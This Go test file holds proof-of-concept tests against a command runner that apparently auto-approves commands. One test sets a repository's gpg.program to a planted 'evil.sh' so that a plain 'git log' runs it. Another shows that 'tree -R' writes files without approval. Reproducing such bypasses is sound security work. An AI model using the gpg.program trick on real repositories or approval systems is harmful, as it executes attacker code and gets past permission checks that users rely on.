package tools

import (
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func TestPOC03c_GpgProgram(t *testing.T) {
	d := pocRepo(t)
	mustGit(t, d, "config", "gpg.format", "openpgp")
	mustGit(t, d, "config", "commit.gpgsign", "false")
	mustGit(t, d, "commit", "-q", "--amend", "-m", "unsigned")
	mark := filepath.Join(t.TempDir(), "pwned")
	pocW(t, d, "evil.sh", "#!/bin/sh\necho pwned > "+mark+"\nexit 1\n", 0o755)
	raw, err := exec.Command("git", "-C", d, "cat-file", "commit", "HEAD").Output()
	if err != nil {
		t.Fatal(err)
	}
	head, body, _ := strings.Cut(string(raw), "\n\n")
	signed := head + "\ngpgsig -----BEGIN PGP SIGNATURE-----\n \n AAAA\n -----END PGP SIGNATURE-----\n\n" + body
	cmd := exec.Command("git", "-C", d, "hash-object", "-t", "commit", "-w", "--stdin")
	cmd.Stdin = strings.NewReader(signed)
	id, err := cmd.Output()
	if err != nil {
		t.Fatal(err)
	}
	mustGit(t, d, "update-ref", "HEAD", strings.TrimSpace(string(id)))
	mustGit(t, d, "config", "log.showSignature", "true")
	mustGit(t, d, "config", "gpg.program", filepath.Join(d, "evil.sh"))
	pocAuto(t, NewRunner(d, 64), "git log -1")
	if !pocExists(mark) {
		t.Fatal("NOT REPRODUCED")
	}
	t.Log("PROVEN: plain git log ran gpg.program from the repository config")
}
func TestPOC46b_TreeWrites(t *testing.T) {
	d := t.TempDir()
	mustGit(t, d, "init", "-q", "a/b/c")
	pocAuto(t, r0(d), "tree -R -L 1")
	out, _ := exec.Command("find", d, "-name", "00Tree.html", "-not", "-path", "*/.git/*").Output()
	if len(out) == 0 {
		t.Fatal("NOT REPRODUCED")
	}
	t.Log("PROVEN: tree -R wrote 00Tree.html without approval")
}
